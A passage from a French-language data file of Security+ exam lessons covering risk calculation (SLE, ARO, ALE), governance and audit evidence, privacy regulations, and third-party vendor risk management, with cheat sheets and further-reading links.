        "heading": "Posséder et traiter le risque"
      },
      {
        "body": [
          "Les registres de risques sont revus trimestriellement et après les changements majeurs, alimentés par le renseignement sur les menaces et les tests de contrôles — évaluation continue, pas rituel annuel.",
          "Suivez le délai de remédiation par gravité avec escalade. Les nouvelles réglementations, les brèches de fournisseurs et les constats de personne clé alimentent tous le même registre."
        ],
        "heading": "Garder le risque vivant"
      },
      {
        "body": [
          "Un parc de 500 portables perd environ 10 portables par an. Chaque portable perdu avec des données non chiffrées pourrait coûter 40 000 $ en notification de brèche et en réponse, donc la perte unique attendue (SLE) est de 40 000 $, le taux d'occurrence annualisé (ARO) est de 10, et la perte annualisée attendue (ALE) est de 400 000 $. Le chiffrement de disque complet coûte 15 000 $ par an en licences et support et réduit le coût de brèche attendu d'un portable perdu à presque zéro.",
          "Le contrôle est clairement justifié : il retire l'essentiel d'une perte annuelle attendue de 400 000 $ pour 15 000 $. Le risque résiduel est le coût du matériel et la faible chance qu'un portable soit volé déverrouillé, ce que la direction peut accepter et enregistrer. Les questions de scénario récompensent exactement cette chaîne : calculer l'ALE, le comparer au coût du contrôle, puis nommer la réponse."
        ],
        "heading": "Une décision de risque travaillée"
      }
    ],
    "overview": [
      "La gestion des risques traduit la sécurité en langage métier : dollars, probabilités et décisions. L'examen teste si vous savez faire les calculs puis prendre la décision — accepter, atténuer, transférer ou éviter.",
      "Cette leçon couvre l'analyse quantitative (SLE, ALE, ARO), le tri qualitatif, la propriété et les registres de risques, et l'économie des contrôles."
    ]
  },
  "secplus-governance-scenarios": {
    "cheatSheet": [
      [
        "Politique / norme / procédure",
        "Exigence / règle précise / étapes"
      ],
      [
        "Audit externe contre interne",
        "Parties qui s'y fient contre direction"
      ],
      [
        "Bonnes preuves",
        "Infalsifiables, générées par l'outil"
      ],
      [
        "Déclencheur RGPD",
        "Personnes concernées de l'UE, où que vous soyez"
      ],
      [
        "Horloge de brèche",
        "Part à la prise de conscience (72 h RGPD)"
      ],
      [
        "HIPAA",
        "PHI + BAA signés dans toute la chaîne"
      ],
      [
        "Réduction du périmètre PCI",
        "Tokénisation / P2PE"
      ],
      [
        "SOC 2 Type II",
        "Efficacité opérationnelle dans le temps"
      ],
      [
        "Minimisation des données",
        "Ne collecter que ce que la finalité exige"
      ],
      [
        "Limitation des finalités",
        "Pas de réutilisation silencieuse"
      ],
      [
        "Responsable contre sous-traitant",
        "Décide pourquoi contre traite comment"
      ],
      [
        "Conformité",
        "Plancher, pas plafond"
      ]
    ],
    "examples": [
      {
        "code": "Rôle              Exemple               Responsabilité\n----------------  --------------------  ------------------------------------\nPropriétaire      VP des ventes         classe les données, approuve l'accès\nDépositaire       Équipe DBA            sauvegardes, chiffrement, applique les contrôles\nIntendant         Responsable CRM       qualité et métadonnées\nResponsable       L'entreprise (RGPD)   décide pourquoi et comment traiter\nSous-traitant     Fournisseur de paie   traite pour le compte du responsable",
        "explanation": "La responsabilité repose sur le propriétaire et le responsable du traitement ; dépositaires et sous-traitants exécutent leurs instructions.",
        "title": "Rôles dans la gouvernance des données"
      }
    ],
    "further_reading": [
      {
        "title": "GDPR full text",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "EU data protection law overview",
        "url": "https://commission.europa.eu/law/law-topic/data-protection_en"
      },
      {
        "title": "NIST SP 800-53 Rev. 5: Security and Privacy Controls",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "La politique énonce l'exigence (approuvée par la direction), les normes nomment les règles précises, les procédures donnent les étapes. Les audits exigent un périmètre précis — systèmes, période, critères — et des preuves infalsifiables, pas des captures d'écran.",
          "Les audits externes servent les parties qui s'y fient (SOC 2 Type II pour les contrats d'entreprise) ; l'audit interne sert la préparation de la direction. Répondez aux constats par des plans de remédiation avec responsable et date."
        ],
        "heading": "Politiques, audits, preuves"
      },
      {
        "body": [
          "L'applicabilité suit les données : les résidents de l'UE déclenchent le RGPD, les dossiers patients déclenchent HIPAA avec des BAA, les données de carte déclenchent PCI DSS. Réduisez le périmètre d'abord — la tokénisation peut faire tomber l'essentiel de PCI.",
          "Les horloges de brèche partent à la prise de conscience : le RGPD donne 72 heures, c'est pourquoi les runbooks de notification pré-assignent responsables et modèles."
        ],
        "heading": "Les réglementations en contexte"
      },
      {
        "body": [
          "La minimisation des données et la limitation des finalités sont les défauts de vie privée : ne collectez que ce que la finalité exige, ne l'utilisez que pour cette finalité. Le responsable du traitement décide du pourquoi, le sous-traitant traite le comment — le DPA doit refléter la réalité.",
          "Passer les audits est nécessaire mais pas suffisant : continuez à durcir au-delà de la liste de contrôle, parce que les auditeurs échantillonnent et les attaquants non."
        ],
        "heading": "Vie privée et le plafond"
      },
      {
        "body": [
          "Les auditeurs testent si un contrôle a fonctionné, pas si un document le décrit. Une politique de mots de passe est une conception ; un export de configuration montrant les réglages imposés, plus un échantillon de comptes testés contre elle, est une preuve. Une politique de revue des accès est une conception ; des registres de revue signés pour chaque trimestre, avec les comptes retirés retracés jusqu'aux tickets, sont des preuves.",
          "Les bonnes preuves sont datées, complètes pour la période, produites par le système plutôt que tapées à la main, et traçables au contrôle qu'elles appuient. Les réponses de scénario qui offrent « montrer la politique à l'auditeur » ou « faire confirmer verbalement par le gestionnaire » sont faibles ; les réponses qui produisent des registres générés par le système pour la période d'audit sont fortes."
        ],
        "heading": "Des preuves qui satisfont un auditeur"
      }
    ],
    "overview": [
      "La gouvernance est la façon dont la sécurité obtient l'autorité : des politiques avec des dents, des audits avec un périmètre, et une conformité qui correspond à des obligations réelles. L'examen teste si vous savez naviguer la machinerie — et connaître ses limites.",
      "Cette leçon couvre la hiérarchie des politiques, les types d'audits et les preuves, l'applicabilité réglementaire et les rôles de vie privée — plus la vérité honnête que la conformité est un plancher, pas un plafond."
    ]
  },
  "secplus-thirdparty-scenarios": {
    "cheatSheet": [
      [
        "Porte d'intégration",
        "Preuve de sécurité avant de signer"
      ],
      [
        "Lire le SOC 2",
        "Période, exceptions, périmètre — pas seulement la lettre"
      ],
      [
        "MSA / SOW / SLA",
        "Conditions / travail / performance mesurable"
      ],
      [
        "Clause de données",
        "Elles sont à vous ; retour + destruction certifiée à la sortie"
      ],
      [
        "Quatrièmes parties",
        "Divulgation + droits d'approbation"
      ],
      [
        "Avis de brèche",
        "Fenêtre contractée (p. ex. 72 h)"
      ],
      [
        "Crédits SLA",
        "Remboursements, pas continuité — obtenez des droits de sortie"
      ],
      [
        "BIA → fournisseurs",
        "Classer par impact RTO/RPO"
      ],
      [
        "Stratégie de sortie",
        "Export testé avant d'en avoir besoin"
      ],
      [
        "Responsabilité partagée",
        "Vous possédez données, accès, configuration"
      ],
      [
        "Réévaluer lors de",
        "Acquisition, renouvellement, brèche"
      ],
      [
        "Échelle de diligence",
        "Basée sur le risque, pas taille unique"
      ]
    ],
    "examples": [
      {
        "code": "Diligence         Rapport SOC 2 Type II, résumé de test d'intrusion, historique de brèches\nContrat           MSA, SLA (99,9 %), DPA, droit d'audit, avis de brèche sous 72 h\nAccès             moindre privilège, comptes nommés, MFA, date d'expiration\nSurveillance      revue annuelle, questionnaire, notations de sécurité\nSortie            retour des données et suppression certifiée",
        "explanation": "Le risque tiers se gère sur tout le cycle de vie ; le contrat est là où les exigences de sécurité deviennent exécutoires.",
        "title": "Liste de contrôle d'intégration d'un fournisseur"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-161 Rev. 1: Cybersecurity Supply Chain Risk Management Practices for Systems and Organizations",
        "url": "https://csrc.nist.gov/pubs/sp/800/161/r1/final"
      },
      {
        "title": "Supply chain security — NCSC",
        "url": "https://www.ncsc.gov.uk/collection/supply-chain-security"
      },
      {
        "title": "CIS Critical Security Controls",
        "url": "https://www.cisecurity.org/controls"
      }
    ],
    "learn": [
      {
        "body": [
          "Évaluez les fournisseurs pendant que vous avez du levier : SOC 2 Type II ou preuve équivalente, lisez les exceptions et le périmètre — pas seulement la lettre d'opinion. Dimensionnez la revue selon l'accès aux données et la criticité.",
          "Les quatrièmes parties sont aussi votre risque : exigez la divulgation et des droits d'approbation sur les sous-traitants ultérieurs. L'open source reçoit le même traitement — SBOM et surveillance des vulnérabilités."
        ],
        "heading": "Évaluer avant de signer"
      },
      {
        "body": [
          "MSA pour les conditions cadres, SOW pour le travail, SLA pour la performance mesurable. Exigez la propriété des données avec retour et destruction à la sortie, des fenêtres de notification de brèche, et un droit d'audit pour les fournisseurs critiques.",
          "Les crédits SLA sont des remboursements, pas une reprise : négociez des droits de résiliation pour les manquements chroniques. Utilisez les renouvellements pour relever la barre."
        ],
        "heading": "Contracter les protections"
      },
      {
        "body": [
          "Une stratégie de sortie testée — export de données prouvé, chemin de migration, coopération contractuelle — se prouve avant d'être nécessaire. Classez les fournisseurs par impact BIA et réévaluez lors des acquisitions.",
          "Responsabilité partagée : le fournisseur sécurise le cloud, vous sécurisez ce que vous y mettez. Le stockage mal configuré est toujours votre brèche."
        ],
        "heading": "Planifier la sortie"
      },
      {
        "body": [
          "Le risque ne finit pas à la signature du contrat. Les fournisseurs changent de propriétaire, déplacent des données vers de nouveaux sous-traitants, subissent des brèches ou laissent leurs certifications expirer. La surveillance continue signifie collecter chaque année le rapport SOC 2 et lire ses exceptions, suivre les notifications de brèche et les notations de sécurité du fournisseur, et réévaluer quand le périmètre du service grandit.",
          "Classez les fournisseurs par risque pour que l'effort corresponde à l'exposition. Un fournisseur détenant des données personnelles de clients ou ayant un accès réseau mérite une revue annuelle et des droits contractuels d'audit ; un fournisseur de mobilier de bureau, non. Gardez l'inventaire à jour : un fournisseur inconnu avec une clé API vers la production est un constat courant après un incident."
        ],
        "heading": "Surveiller un fournisseur après l'intégration"
      }
    ],
    "overview": [
      "Votre sécurité dépend maintenant d'autres entreprises : leurs brèches deviennent vos notifications de brèche. L'examen teste si vous savez gouverner la chaîne d'approvisionnement — évaluer, contracter et sortir.",
      "Cette leçon couvre l'évaluation des fournisseurs, les instruments contractuels, les quatrièmes parties, le risque de concentration et la continuité : la stratégie de sortie que vous prouvez avant d'en avoir besoin."
    ]
  }
};
